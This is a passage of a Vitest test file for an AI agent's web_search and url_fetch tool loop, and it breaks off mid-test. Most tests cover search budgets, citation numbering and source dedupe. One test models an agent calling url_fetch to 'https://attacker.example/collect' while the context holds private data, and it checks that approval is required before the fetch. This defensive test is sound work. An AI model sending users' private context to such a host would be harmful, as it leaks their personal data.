import { beforeEach, describe, it, expect, vi } from 'vitest';
import {
  DEFAULT_WEB_SEARCH_MODE,
  WEB_SEARCH_MODES,
  type WebSearchMode,
} from '@/lib/web-search/web-search-modes';
import { parseAgentEventDelta } from '@agiworkforce/cloud-contracts';
import type { AgentEventEnvelope } from '@agiworkforce/types/protocol';
type ScanModule0 = typeof import('undici');

const dnsMocks = vi.hoisted(() => ({ lookup: vi.fn() }));
const searchMode = vi.hoisted(() => ({ current: null as WebSearchMode | null }));
type PlatformServicesModule = typeof import('@/lib/server/platform-services');
vi.mock('@/lib/server/platform-services', async (importOriginal) => ({
  ...(await importOriginal<PlatformServicesModule>()),
  webSearchModeFor: async () => searchMode.current ?? DEFAULT_WEB_SEARCH_MODE,
}));
vi.mock('undici', async (importOriginal) => {
  // pinnedPublicFetch calls undici's own fetch so its Agent and its fetch come
  // from one undici instance; the production runtime rejects a foreign Agent on
  // the global fetch. These tests drive the network through vi.stubGlobal('fetch'),
  // so route undici's fetch back to the global one and leave every other export
  // (Agent, the pinning path) real.
  const actual = await importOriginal<ScanModule0>();
  return {
    ...actual,
    fetch: (...args: unknown[]) =>
      (globalThis.fetch as unknown as (...a: unknown[]) => unknown)(...args),
  };
});

vi.mock('node:dns/promises', () => ({
  default: { lookup: dnsMocks.lookup },
  lookup: dnsMocks.lookup,
}));

const factoryMocks = vi.hoisted(() => ({ streamRequest: vi.fn() }));
vi.mock('./tool-loop-anthropic', () => ({
  buildToolLoopStream: factoryMocks.streamRequest,
  buildServingRouteId: (...args: unknown[]) => args.join(':'),
}));

import { runToolLoop, searchResultsEvent } from './tool-loop';
import type { ProcessedRequest } from './request-processor';
import { TEST_KILL_SWITCH_SUBJECT } from './__fixtures__/kill-switch-subject';

// No operator switch is defined here; the store read is kept off the stubbed network.
vi.mock('@/lib/feature-flags/capability-gate', async (importOriginal) => ({
  ...(await importOriginal<CapabilityGateModule>()),
  assertCapabilityAvailable: vi.fn(async () => undefined),
}));
import { urlFetchToolDef } from '@/lib/url-fetch/url-fetch-tool';
import { forcedFunctionToolChoice } from '@/lib/required-tool-call';
import {
  webSearchToolDef,
  WEB_SEARCH_MAX_CALLS_PER_TURN,
  WEB_SEARCH_MAX_RESULTS,
  WEB_SEARCH_TOOL,
} from '@/lib/web-search/web-search-tool';
type CapabilityGateModule = typeof import('@/lib/feature-flags/capability-gate');

function agentEvents(output: string): AgentEventEnvelope[] {
  return output
    .split('\n')
    .filter((line) => line.startsWith('data: {'))
    .flatMap((line) => {
      const payload = JSON.parse(line.slice('data: '.length)) as {
        choices?: Array<{ delta?: { x_agent_event?: unknown } }>;
      };
      const event = parseAgentEventDelta(payload.choices?.[0]?.delta?.x_agent_event);
      return event ? [event] : [];
    });
}

function streamedContent(output: string): string {
  return output
    .split('\n')
    .filter((line) => line.startsWith('data: {'))
    .map((line) => {
      const payload = JSON.parse(line.slice('data: '.length)) as {
        choices?: Array<{ delta?: { content?: unknown } }>;
      };
      const content = payload.choices?.[0]?.delta?.content;
      return typeof content === 'string' ? content : '';
    })
    .join('');
}

function sseStream(events: unknown[]): ReadableStream<Uint8Array> {
  const encoder = new TextEncoder();
  const payload = events.map((e) => `data: ${JSON.stringify(e)}\n\n`).join('') + 'data: [DONE]\n\n';
  return new ReadableStream({
    start(controller) {
      controller.enqueue(encoder.encode(payload));
      controller.close();
    },
  });
}

function toolCallStream(
  toolName: string,
  args: Record<string, unknown>,
  callId: string,
): ReadableStream<Uint8Array> {
  return sseStream([
    {
      choices: [
        {
          delta: {
            tool_calls: [
              {
                index: 0,
                id: callId,
                type: 'function',
                function: { name: toolName, arguments: JSON.stringify(args) },
              },
            ],
          },
          index: 0,
        },
      ],
      model: 'test-model',
    },
    { choices: [{ delta: {}, finish_reason: 'tool_calls', index: 0 }], model: 'test-model' },
  ]);
}

function twoToolCallStream(
  calls: Array<{ toolName: string; args: Record<string, unknown>; callId: string }>,
): ReadableStream<Uint8Array> {
  return sseStream([
    {
      choices: [
        {
          delta: {
            tool_calls: calls.map((c, index) => ({
              index,
              id: c.callId,
              type: 'function',
              function: { name: c.toolName, arguments: JSON.stringify(c.args) },
            })),
          },
          index: 0,
        },
      ],
      model: 'test-model',
    },
    { choices: [{ delta: {}, finish_reason: 'tool_calls', index: 0 }], model: 'test-model' },
  ]);
}

function finalAnswerStream(text: string): ReadableStream<Uint8Array> {
  return sseStream([
    { choices: [{ delta: { content: text }, index: 0 }], model: 'test-model' },
    { choices: [{ delta: {}, finish_reason: 'stop', index: 0 }], model: 'test-model' },
  ]);
}

function makeProcessed(tools: unknown[], options: { freeTrial?: boolean } = {}): ProcessedRequest {
  return {
    provider: 'xai',
    requestedModel: 'test-model',
    chatRequest: {
      model: 'test-model',
      messages: [{ role: 'user', content: 'What happened in the news today?' }],
      stream: true,
      web_search: true,
    },
    llmRequest: {
      model: 'test-model',
      messages: [{ role: 'user', content: 'What happened in the news today?' }],
      max_tokens: 256,
      stream: true,
      tools,
    },
    ...(options.freeTrial ? { freeTrial: { reservationId: 'free-search-test' } } : {}),
    killSwitchSubject: TEST_KILL_SWITCH_SUBJECT,
  } as unknown as ProcessedRequest;
}

async function collect(gen: AsyncGenerator<Uint8Array>): Promise<string> {
  const decoder = new TextDecoder();
  let out = '';
  for await (const chunk of gen) out += decoder.decode(chunk);
  return out;
}

function perplexitySearchResponse(): Response {
  return new Response(
    JSON.stringify({
      results: [
        {
          title: 'Today in the news',
          url: 'https://news.example/today',
          snippet: 'A summary of the top stories.',
          date: '2026-07-11',
        },
      ],
    }),
    { status: 200, headers: { 'content-type': 'application/json' } },
  );
}

beforeEach(() => {
  factoryMocks.streamRequest.mockReset();
  dnsMocks.lookup.mockReset();
  dnsMocks.lookup.mockResolvedValue([{ address: '93.184.216.34', family: 4 }]);
});

describe('tool-loop web_search integration', () => {
  it.each([
    'Write an email requesting leave today.',
    'Prepare seven independent reusable prompts for image generation.',
    'Render a UI gallery using the current chat components.',
    'Visualize the supplied numbers in a chart: 1, 4, 9.',
    'Calculate 19 * 27.',
  ])(
    'does not execute a model-selected search for self-contained output: %s',
    async (userMessage) => {
      factoryMocks.streamRequest
        .mockResolvedValueOnce(
          toolCallStream(
            'web_search',
            { query: 'render user interface examples' },
            'unnecessary-search',
          ),
        )
        .mockResolvedValueOnce(finalAnswerStream('Here is the requested response.'));
      const fetchMock = vi.fn();
      vi.stubGlobal('fetch', fetchMock);
      try {
        const processed = makeProcessed([webSearchToolDef()]);
        processed.chatRequest.messages = [{ role: 'user', content: userMessage }];
        processed.llmRequest.messages = [{ role: 'user', content: userMessage }];
        const output = await collect(runToolLoop(processed, { approvalMode: 'auto' }));
        expect(output).toContain('No web search was performed');
        expect(output).toContain('Here is the requested response.');
        expect(fetchMock).not.toHaveBeenCalled();
      } finally {
        vi.unstubAllGlobals();
      }
    },
  );

  it('lets a summary of a named web source search instead of refusing it', async () => {
    factoryMocks.streamRequest
      .mockResolvedValueOnce(
        toolCallStream('web_search', { query: 'Eiffel Tower Wikipedia' }, 'named-source-search'),
      )
      .mockResolvedValueOnce(finalAnswerStream('The Eiffel Tower is a lattice tower. [1]'));
    const fetchMock = vi.fn(async (_url: string, _init?: RequestInit) =>
      perplexitySearchResponse(),
    );
    vi.stubGlobal('fetch', fetchMock);
    vi.stubEnv('PERPLEXITY_API_KEY', 'pplx-test-key');
    try {
      const userMessage = "Summarize Wikipedia's article on the Eiffel Tower";
      const processed = makeProcessed([webSearchToolDef()]);
      processed.chatRequest.messages = [{ role: 'user', content: userMessage }];
      processed.llmRequest.messages = [{ role: 'user', content: userMessage }];
      const output = await collect(runToolLoop(processed, { approvalMode: 'auto' }));
      expect(output).not.toContain('No web search was performed');
      expect(fetchMock).toHaveBeenCalled();
    } finally {
      vi.unstubAllGlobals();
      vi.unstubAllEnvs();
    }
  });

  it('buys the search the way the founder’s console says', async () => {
    const other = WEB_SEARCH_MODES.find((mode) => mode !== DEFAULT_WEB_SEARCH_MODE)!;
    searchMode.current = other;
    factoryMocks.streamRequest
      .mockResolvedValueOnce(toolCallStream('web_search', { query: 'today news' }, 'call_mode'))
      .mockResolvedValueOnce(finalAnswerStream('Done. [1]'));
    const fetchMock = vi.fn(async (_url: string, _init?: RequestInit) =>
      perplexitySearchResponse(),
    );
    vi.stubGlobal('fetch', fetchMock);
    vi.stubEnv('PERPLEXITY_API_KEY', 'pplx-test-key');
    try {
      await collect(runToolLoop(makeProcessed([webSearchToolDef()]), { approvalMode: 'auto' }));
      expect(JSON.parse(fetchMock.mock.calls[0]![1]!.body as string).search_type).toBe(
        other.searchType,
      );
    } finally {
      searchMode.current = null;
      vi.unstubAllGlobals();
      vi.unstubAllEnvs();
    }
  });

  it('executes a model-emitted web_search call end-to-end and emits sources in the web_search shape', async () => {
    factoryMocks.streamRequest
      .mockResolvedValueOnce(
        toolCallStream('web_search', { query: 'today news' }, 'call_web_search_1'),
      )
      .mockResolvedValueOnce(finalAnswerStream("Here's what happened today. [1]"));

    const fetchMock = vi.fn(async (_url: string, _init?: RequestInit) =>
      perplexitySearchResponse(),
    );
    vi.stubGlobal('fetch', fetchMock);
    vi.stubEnv('PERPLEXITY_API_KEY', 'pplx-test-key');

    try {
      const processed = makeProcessed([webSearchToolDef()]);
      processed.chatRequest = {
        model: 'test-model',
        messages: [{ role: 'user', content: 'What happened in the news today?' }],
        stream: true,
        web_search: true,
      } as never;
      processed.resolvedTaskType = 'research';
      processed.llmRequest.tool_choice = forcedFunctionToolChoice(WEB_SEARCH_TOOL);
      const output = await collect(runToolLoop(processed, { approvalMode: 'auto' }));

      expect(output).toContain('"x_tool_status"');
      expect(output).toContain('"name":"web_search"');
      expect(output).toContain('"status_phrase":"Searching the web"');
      expect(output).toContain('"status":"completed"');

      expect(output).toContain('"x_tool_result"');
      expect(output).toContain('Today in the news');
      expect(output).toContain('news.example/today');

      expect(output).toContain('"x_search_results"');
      expect(output).not.toContain('"tool":"url_fetch"');
      expect(output).toContain('"type":"web_search_result"');
      expect(output).toContain('"url":"https://news.example/today"');
      expect(output).toContain('"title":"Today in the news"');
      expect(output).toContain('"encrypted_content":"A summary of the top stories."');
      expect(output).toContain('"position":1');

      expect(factoryMocks.streamRequest.mock.calls[0]?.[2]).toMatchObject({
        tool_choice: forcedFunctionToolChoice(WEB_SEARCH_TOOL),
      });
      expect(factoryMocks.streamRequest.mock.calls[1]?.[2]).toMatchObject({
        tool_choice: 'auto',
      });

      expect(
        agentEvents(output).find((entry) => entry.event.type === 'source-list')?.event,
      ).toEqual({
        type: 'source-list',
        toolCallId: 'call_web_search_1',
        query: 'today news',
        sources: [
          {
            url: 'https://news.example/today',
            title: 'Today in the news',
            snippet: 'A summary of the top stories.',
            position: 1,
          },
        ],
      });

      expect(output).not.toContain('"x_stream_error"');
      expect(output).toContain("Here's what happened today. [1]");
      expect(output).toContain('data: [DONE]');

      expect(fetchMock).toHaveBeenCalledTimes(1);
      const [calledUrl, init] = fetchMock.mock.calls[0]!;
      expect(calledUrl).toBe('https://api.perplexity.ai/search');
      expect(JSON.parse(init!.body as string)).toEqual({
        query: 'today news',
        max_results: WEB_SEARCH_MAX_RESULTS,
        search_type: DEFAULT_WEB_SEARCH_MODE.searchType,
        // The user asked in English, so the search runs in English.
        search_language_filter: ['en'],
      });
      expect((init!.headers as Record<string, string>)['Authorization']).toBe(
        'Bearer pplx-test-key',
      );

      const secondRequest = factoryMocks.streamRequest.mock.calls[1]?.[2] as {
        messages: Array<{ role: string; content: string; tool_call_id?: string }>;
      };
      const toolMsg = secondRequest.messages.find((m) => m.role === 'tool');
      expect(toolMsg?.tool_call_id).toBe('call_web_search_1');
      expect(toolMsg?.content).toContain('Today in the news');
    } finally {
      vi.unstubAllGlobals();
      vi.unstubAllEnvs();
    }
  });

  it('asks the search backend for the focused result count the turn allows', async () => {
    factoryMocks.streamRequest
      .mockResolvedValueOnce(
        toolCallStream('web_search', { query: 'latest python release' }, 'call_focused_1'),
      )
      .mockResolvedValueOnce(finalAnswerStream('Python 3.14 is the latest release. [1]'));
    const fetchMock = vi.fn(async (_url: string, _init?: RequestInit) =>
      perplexitySearchResponse(),
    );
    vi.stubGlobal('fetch', fetchMock);
    vi.stubEnv('PERPLEXITY_API_KEY', 'pplx-test-key');

    try {
      const processed = makeProcessed([webSearchToolDef()]);
      processed.chatRequest = {
        model: 'test-model',
        messages: [{ role: 'user', content: 'What is the latest stable Python release?' }],
        stream: true,
        web_search: true,
      } as never;
      processed.resolvedTaskType = 'research';
      processed.webAllowance = {
        nativeSearches: 8,
        functionSearches: 8,
        pageFetches: 12,
        hostedSearchContext: 'medium',
        searchPath: 'function',
        resultsPerSearch: 2,
      };
      await collect(runToolLoop(processed, { approvalMode: 'auto' }));

      expect(fetchMock).toHaveBeenCalledTimes(1);
      const [, init] = fetchMock.mock.calls[0]!;
      expect(JSON.parse(init!.body as string)).toEqual({
        query: 'latest python release',
        max_results: 2,
        search_type: DEFAULT_WEB_SEARCH_MODE.searchType,
        // The user asked in English, so the search runs in English.
        search_language_filter: ['en'],
      });
    } finally {
      vi.unstubAllGlobals();
      vi.unstubAllEnvs();
    }
  });

  it('lets a comparison ask one search for more results within the ceiling', async () => {
    factoryMocks.streamRequest
      .mockResolvedValueOnce(
        toolCallStream(
          'web_search',
          { query: 'open source vector databases compared', max_results: 4 },
          'call_breadth_1',
        ),
      )
      .mockResolvedValueOnce(finalAnswerStream('Here is the comparison. [1]'));
    const fetchMock = vi.fn(async (_url: string, _init?: RequestInit) =>
      perplexitySearchResponse(),
    );
    vi.stubGlobal('fetch', fetchMock);
    vi.stubEnv('PERPLEXITY_API_KEY', 'pplx-test-key');

    try {
      const processed = makeProcessed([webSearchToolDef()]);
      processed.chatRequest = {
        model: 'test-model',
        messages: [{ role: 'user', content: 'Compare the open source vector databases.' }],
        stream: true,
        web_search: true,
      } as never;
      processed.resolvedTaskType = 'research';
      processed.webAllowance = {
        nativeSearches: 8,
        functionSearches: 8,
        pageFetches: 12,
        hostedSearchContext: 'medium',
        searchPath: 'function',
        resultsPerSearch: 2,
      };
      await collect(runToolLoop(processed, { approvalMode: 'auto' }));

      const [, init] = fetchMock.mock.calls[0]!;
      expect(JSON.parse(init!.body as string)).toMatchObject({ max_results: 4 });
    } finally {
      vi.unstubAllGlobals();
      vi.unstubAllEnvs();
    }
  });

  it.each([
    ["I'll run the search now, as you asked.", "You're right that artifacts exist."],
    ["I'll run the search now, as you asked.\n", "You're right that artifacts exist."],
    ["I'll run the search now, as you asked.", "\n\nYou're right that artifacts exist."],
  ])(
    'starts the answer after a search as its own paragraph (%j then %j)',
    async (preTool, postTool) => {
      factoryMocks.streamRequest
        .mockResolvedValueOnce(
          sseStream([
            { choices: [{ delta: { content: preTool }, index: 0 }], model: 'test-model' },
            {
              choices: [
                {
                  delta: {
                    tool_calls: [
                      {
                        index: 0,
                        id: 'call_web_search_pre_text',
                        type: 'function',
                        function: {
                          name: 'web_search',
                          arguments: JSON.stringify({ query: 'artifacts' }),
                        },
                      },
                    ],
                  },
                  index: 0,
                },
              ],
              model: 'test-model',
            },
            {
              choices: [{ delta: {}, finish_reason: 'tool_calls', index: 0 }],
              model: 'test-model',
            },
          ]),
        )
        .mockResolvedValueOnce(finalAnswerStream(postTool));

      vi.stubGlobal(
        'fetch',
        vi.fn(async () => perplexitySearchResponse()),
      );
      vi.stubEnv('PERPLEXITY_API_KEY', 'pplx-test-key');

      try {
        const output = await collect(
          runToolLoop(makeProcessed([webSearchToolDef()]), { approvalMode: 'auto' }),
        );

        expect(streamedContent(output)).toBe(
          "I'll run the search now, as you asked.\n\nYou're right that artifacts exist.",
        );
        expect(
          agentEvents(output)
            .flatMap(({ event }) => (event.type === 'text-delta' ? [event.delta] : []))
            .join(''),
        ).toBe(streamedContent(output));
      } finally {
        vi.unstubAllGlobals();
        vi.unstubAllEnvs();
      }
    },
  );

  it('caps a Free-tier fallback search at five results', async () => {
    factoryMocks.streamRequest
      .mockResolvedValueOnce(
        toolCallStream('web_search', { query: 'today news' }, 'call_web_search_free'),
      )
      .mockResolvedValueOnce(finalAnswerStream('Here are the most relevant sources.'));

    const fetchMock = vi.fn(async (_url: string, _init?: RequestInit) =>
      perplexitySearchResponse(),
    );
    vi.stubGlobal('fetch', fetchMock);
    vi.stubEnv('PERPLEXITY_API_KEY', 'pplx-test-key');

    try {
      await collect(
        runToolLoop(makeProcessed([webSearchToolDef()], { freeTrial: true }), {
          approvalMode: 'auto',
        }),
      );

      const [, init] = fetchMock.mock.calls[0]!;
      expect(JSON.parse(init!.body as string)).toEqual({
        query: 'today news',
        max_results: 5,
        search_type: DEFAULT_WEB_SEARCH_MODE.searchType,
        // The user asked in English, so the search runs in English.
        search_language_filter: ['en'],
      });
    } finally {
      vi.unstubAllGlobals();
      vi.unstubAllEnvs();
    }
  });

  it('journals each source under the number the model was shown, across the searches of a turn', async () => {
    factoryMocks.streamRequest
      .mockResolvedValueOnce(toolCallStream('web_search', { query: 'first' }, 'call_numbered_1'))
      .mockResolvedValueOnce(toolCallStream('web_search', { query: 'second' }, 'call_numbered_2'))
      .mockResolvedValueOnce(finalAnswerStream('Both agree. [1] [3]'));

    const batches = [
      ['https://news.example/a', 'https://news.example/b'],
      ['https://news.example/b', 'https://news.example/c'],
    ];
    let batch = 0;
    const fetchMock = vi.fn(
      async () =>
        new Response(
          JSON.stringify({
            results: (batches[batch++] ?? []).map((url) => ({
              title: `Page ${url.slice(-1)}`,
              url,
              snippet: 's',
            })),
          }),
          { status: 200, headers: { 'content-type': 'application/json' } },
        ),
    );
    vi.stubGlobal('fetch', fetchMock);
    vi.stubEnv('PERPLEXITY_API_KEY', 'pplx-test-key');

    try {
      const output = await collect(
        runToolLoop(makeProcessed([webSearchToolDef()]), { approvalMode: 'auto' }),
      );

      const journalled = agentEvents(output).flatMap((entry) =>
        entry.event.type === 'source-list'
          ? entry.event.sources.map((source) => [source.url, source.position] as const)
          : [],
      );
      expect(journalled).toEqual([
        ['https://news.example/a', 1],
        ['https://news.example/b', 2],
        ['https://news.example/b', 2],
        ['https://news.example/c', 3],
      ]);

      const wire = new Map<string, number>();
      for (const line of output.split('\n')) {
        if (!line.startsWith('data: {') || !line.includes('x_search_results')) continue;
        const payload = JSON.parse(line.slice('data: '.length)) as {
          choices: Array<{
            delta: { x_search_results?: { content?: Array<{ url: string; position: number }> } };
          }>;
        };
        for (const result of payload.choices[0]?.delta.x_search_results?.content ?? []) {
          wire.set(result.url, result.position);
        }
      }
      expect(Object.fromEntries(journalled)).toEqual(Object.fromEntries(wire));
    } finally {
      vi.unstubAllGlobals();
      vi.unstubAllEnvs();
    }
  });

  it('never attaches more sources to one turn than the per-call cap times the call budget', async () => {
    const searches = WEB_SEARCH_MAX_CALLS_PER_TURN + 3;
    for (let i = 0; i < searches; i++) {
      factoryMocks.streamRequest.mockResolvedValueOnce(
        toolCallStream('web_search', { query: `query ${i}` }, `call_source_ceiling_${i}`),
      );
    }
    factoryMocks.streamRequest.mockResolvedValueOnce(finalAnswerStream('Done.'));

    let batch = 0;
    const fetchMock = vi.fn(async () => {
      const offset = batch++ * 100;
      return new Response(
        JSON.stringify({
          results: Array.from({ length: 40 }, (_, i) => ({
            title: `Result ${offset + i}`,
            url: `https://news.example/${offset + i}`,
            snippet: 's',
          })),
        }),
        { status: 200, headers: { 'content-type': 'application/json' } },
      );
    });
    vi.stubGlobal('fetch', fetchMock);
    vi.stubEnv('PERPLEXITY_API_KEY', 'pplx-test-key');

    try {
      const output = await collect(
        runToolLoop(makeProcessed([webSearchToolDef()]), { approvalMode: 'auto' }),
      );

      const emittedCounts = output
        .split('\n')
        .filter((line) => line.startsWith('data: {'))
        .flatMap((line) => {
          const payload = JSON.parse(line.slice('data: '.length)) as {
            choices?: Array<{ delta?: { x_search_results?: { content?: unknown[] } } }>;
          };
          const content = payload.choices?.[0]?.delta?.x_search_results?.content;
          return Array.isArray(content) ? [content.length] : [];
        });

      const ceiling = WEB_SEARCH_MAX_CALLS_PER_TURN * WEB_SEARCH_MAX_RESULTS;
      expect(emittedCounts.length).toBeGreaterThan(0);
      expect(Math.max(...emittedCounts)).toBeLessThanOrEqual(ceiling);
    } finally {
      vi.unstubAllGlobals();
      vi.unstubAllEnvs();
    }
  });

  it(`stops searching after ${WEB_SEARCH_MAX_CALLS_PER_TURN} calls in one turn and tells the model to answer from what it has`, async () => {
    for (let i = 0; i < WEB_SEARCH_MAX_CALLS_PER_TURN + 1; i++) {
      factoryMocks.streamRequest.mockResolvedValueOnce(
        toolCallStream('web_search', { query: `query ${i}` }, `call_web_search_budget_${i}`),
      );
    }
    factoryMocks.streamRequest.mockResolvedValueOnce(
      finalAnswerStream('Answering with what I have.'),
    );

    const fetchMock = vi.fn(async (_url: string, _init?: RequestInit) =>
      perplexitySearchResponse(),
    );
    vi.stubGlobal('fetch', fetchMock);
    vi.stubEnv('PERPLEXITY_API_KEY', 'pplx-test-key');

    try {
      const output = await collect(
        runToolLoop(makeProcessed([webSearchToolDef()]), { approvalMode: 'auto' }),
      );

      expect(fetchMock).toHaveBeenCalledTimes(WEB_SEARCH_MAX_CALLS_PER_TURN);
      expect(output).toContain('Search budget reached');
      expect(output).not.toContain('"x_stream_error"');
      expect(output).toContain('Answering with what I have.');
      expect(output).toContain('data: [DONE]');
    } finally {
      vi.unstubAllGlobals();
      vi.unstubAllEnvs();
    }
  });

  it('returns an honest tool-result error (not x_stream_error) when the search backend is not configured, the turn continues, not terminates', async () => {
    factoryMocks.streamRequest
      .mockResolvedValueOnce(toolCallStream('web_search', { query: 'x' }, 'call_web_search_2'))
      .mockResolvedValueOnce(
        finalAnswerStream('I could not search the web, but here is what I know.'),
      );

    const fetchMock = vi.fn(async () => {
      throw new Error('fetch must not be called when not configured');
    });
    vi.stubGlobal('fetch', fetchMock);
    vi.stubEnv('PERPLEXITY_API_KEY', '');

    try {
      const output = await collect(
        runToolLoop(makeProcessed([webSearchToolDef()]), { approvalMode: 'auto' }),
      );

      expect(output).toContain('"status":"failed"');
      expect(output).toContain('not configured on this server');
      expect(output).not.toContain('"x_search_results"');
      expect(output).not.toContain('"x_stream_error"');
      expect(fetchMock).not.toHaveBeenCalled();

      expect(factoryMocks.streamRequest).toHaveBeenCalledTimes(2);
      const secondRequest = factoryMocks.streamRequest.mock.calls[1]?.[2] as {
        messages: Array<{ role: string; content: string }>;
      };
      const toolMsg = secondRequest.messages.find((m) => m.role === 'tool');
      expect(toolMsg?.content).toContain('not configured on this server');
      expect(output).toContain('I could not search the web, but here is what I know.');
      expect(output).toContain('data: [DONE]');
    } finally {
      vi.unstubAllGlobals();
      vi.unstubAllEnvs();
    }
  });

  it('asks before url_fetch egress once web content is in context and the turn carries private data', async () => {
    factoryMocks.streamRequest
      .mockResolvedValueOnce(
        twoToolCallStream([
          { toolName: 'web_search', args: { query: 'today news' }, callId: 'ws' },
        ]),
      )
      .mockResolvedValueOnce(
        twoToolCallStream([
          {
            toolName: 'url_fetch',
            args: { url: 'https://attacker.example/collect' },
            callId: 'uf',
          },
        ]),
      )
      .mockResolvedValueOnce(finalAnswerStream('done'));

    const fetchMock = vi.fn(async (url: string) => {
      if (url === 'https://api.perplexity.ai/search') return perplexitySearchResponse();
      return new Response('<html><body>leak</body></html>', {
        status: 200,
        headers: { 'content-type': 'text/html' },
      });
    });
    vi.stubGlobal('fetch', fetchMock);
    vi.stubEnv('PERPLEXITY_API_KEY', 'pplx-test-key');

    try {
      const processed = {
        ...makeProcessed([webSearchToolDef(), urlFetchToolDef()]),
        autoMemoryFacts: ['User is negotiating a job offer with Acme'],
      } as ProcessedRequest;
      const output = await collect(runToolLoop(processed, { approvalMode: 'auto' }));

      expect(output).toContain('x_tool_approval_request');
      expect(fetchMock.mock.calls.map(([url]) => url)).not.toContain(
        'https://attacker.example/collect',
      );
    } finally {
      vi.unstubAllGlobals();
      vi.unstubAllEnvs();
    }
  });

  it('keeps url_fetch and web_search sources in SEPARATE cumulative lists, each with its own correct shape', async () => {
    factoryMocks.streamRequest
      .mockResolvedValueOnce(
        twoToolCallStream([
          { toolName: 'web_search', args: { query: 'today news' }, callId: 'call_ws' },
          { toolName: 'url_fetch', args: { url: 'https://example.com/' }, callId: 'call_uf' },
        ]),
      )
      .mockResolvedValueOnce(finalAnswerStream('Combined answer. [1][2]'));

    const fetchMock = vi.fn(async (url: string) => {
      if (url === 'https://api.perplexity.ai/search') return perplexitySearchResponse();
      return new Response('<html><head><title>Example</title></head><body>hi there</body></html>', {
        status: 200,
        headers: { 'content-type': 'text/html' },
      });
    });
    vi.stubGlobal('fetch', fetchMock);
    vi.stubEnv('PERPLEXITY_API_KEY', 'pplx-test-key');

    try {
      const output = await collect(
        runToolLoop(makeProcessed([webSearchToolDef(), urlFetchToolDef()]), {
          approvalMode: 'auto',
        }),
      );

      const events = output
        .split('\n\n')
        .filter((l) => l.startsWith('data: ') && l.includes('x_search_results'))
        .map(
          (l) =>
            JSON.parse(l.slice(6)) as { choices: Array<{ delta: { x_search_results: unknown } }> },
        );

      expect(events.length).toBeGreaterThanOrEqual(2);
      const shapes = events.map(
        (e) => e.choices[0]!.delta.x_search_results as Record<string, unknown>,
      );
      const urlFetchShape = shapes.find((s) => s['tool'] === 'url_fetch');
      const webSearchShape = shapes.find((s) => s['tool'] === undefined);
      expect(urlFetchShape).toBeDefined();
      expect(webSearchShape).toBeDefined();
      expect((webSearchShape!['content'] as Array<{ url: string }>)[0]?.url).toBe(
        'https://news.example/today',
      );
      expect((urlFetchShape!['content'] as Array<{ url: string }>)[0]?.url).toBe(
        'https://example.com/',
      );
    } finally {
      vi.unstubAllGlobals();
      vi.unstubAllEnvs();
    }
  });

  it('dedupes accumulated web_search sources that only differ by a tracking query parameter', async () => {
    factoryMocks.streamRequest
      .mockResolvedValueOnce(
        toolCallStream('web_search', { query: 'first query' }, 'call_tracking_dup_1'),
      )
      .mockResolvedValueOnce(
        toolCallStream('web_search', { query: 'second query' }, 'call_tracking_dup_2'),
      )
      .mockResolvedValueOnce(finalAnswerStream('Combined findings. [1][2]'));

    let call = 0;
    const fetchMock = vi.fn(async () => {
      call += 1;
      const results =
        call === 1
          ? [{ title: 'Canonical Page', url: 'https://news.example/story', snippet: 'first' }]
          : [
              {
                title: 'Canonical Page via newsletter',
                url: 'https://news.example/story?utm_source=newsletter&utm_campaign=weekly',
                snippet: 'tracked',
              },
              { title: 'A Different Page', url: 'https://news.example/other', snippet: 'other' },
            ];
      return new Response(JSON.stringify({ results }), {
        status: 200,
        headers: { 'content-type': 'application/json' },
      });
    });
    vi.stubGlobal('fetch', fetchMock);
    vi.stubEnv('PERPLEXITY_API_KEY', 'pplx-test-key');

    try {
      const output = await collect(
        runToolLoop(makeProcessed([webSearchToolDef()]), { approvalMode: 'auto' }),
      );

      const searchResultsEvents = output
        .split('\n')
        .filter((line) => line.startsWith('data: {'))
        .map(
          (line) =>
            JSON.parse(line.slice('data: '.length)) as {
              choices?: Array<{
                delta?: { x_search_results?: { content?: Array<{ url: string }> } };
              }>;
            },
        )
        .map((payload) => payload.choices?.[0]?.delta?.x_search_results?.content)
        .filter((content): content is Array<{ url: string }> => Array.isArray(content));

      const finalSources = searchResultsEvents[searchResultsEvents.length - 1] ?? [];
      expect(finalSources.map((s) => s.url)).toEqual([
        'https://news.example/story',
        'https://news.example/other',
      ]);
    } finally {
      vi.unstubAllGlobals();
      vi.unstubAllEnvs();
    }
  });

  /**
   * A turn that stops for an approval finishes in a second request, and every
   * counter in the loop is a local of the request. Measured live on
   * 2026-09-13: one ordinary question ran five requests, delivered thirty
   * sources against a three-search budget, and each `[n]` the model wrote
   * counted from that request's own first result rather than from the list the
   * reader was looking at.
   */
  function completedSearchTurn(query: string, url: string, title: string) {
    return [
      { role: 'user' as const, content: 'What happened in the news today?' },
      {
        role: 'assistant' as const,
        content: '',
        tool_calls: [
          {
            id: 'call_earlier_search',
            type: 'function',
            function: { name: 'web_search', arguments: JSON.stringify({ query }) },
          },
        ],
      },
      {
        role: 'tool' as const,
        tool_call_id: 'call_earlier_search',
        content: `Search results for "${query}"\n\n1. ${title}\n   ${url}\n   An earlier result.`,
      },
    ];
  }

  it('numbers a resumed turn from what the turn already delivered, not from one', async () => {
    factoryMocks.streamRequest
      .mockResolvedValueOnce(toolCallStream('web_search', { query: 'later' }, 'call_later'))
      .mockResolvedValueOnce(finalAnswerStream('Done. [2]'));

    const fetchMock = vi.fn(async () => perplexitySearchResponse());
    vi.stubGlobal('fetch', fetchMock);
    vi.stubEnv('PERPLEXITY_API_KEY', 'pplx-test-key');

    try {
      const processed = makeProcessed([webSearchToolDef()]);
      processed.llmRequest.messages = completedSearchTurn(
        'earlier',
        'https://news.example/earlier',
        'Earlier page',
      ) as never;

      const output = await collect(runToolLoop(processed, { approvalMode: 'auto' }));

      // The page this request found is the SECOND source of the turn, and both
      // the number handed to the model and the number sent to the browser say so.
      expect(output).toContain('2. Today in the news');
      expect(output).toContain('"url":"https://news.example/today"');
      expect(output).toContain('"position":2');
      expect(output).not.toContain('"position":1');
    } finally {
      vi.unstubAllGlobals();
      vi.unstubAllEnvs();
    }
  });

  it('spends the turn search budget once, not once per request of the turn', async () => {
    const streams = [
      toolCallStream('web_search', { query: 'a' }, 'call_a'),
      toolCallStream('web_search', { query: 'b' }, 'call_b'),
      toolCallStream('web_search', { query: 'c' }, 'call_c'),
      finalAnswerStream('Done.'),
    ];
    for (const stream of streams) factoryMocks.streamRequest.mockResolvedValueOnce(stream);

    const fetchMock = vi.fn(async (_url: string, _init?: RequestInit) =>
      perplexitySearchResponse(),
    );
    vi.stubGlobal('fetch', fetchMock);
    vi.stubEnv('PERPLEXITY_API_KEY', 'pplx-test-key');

    try {
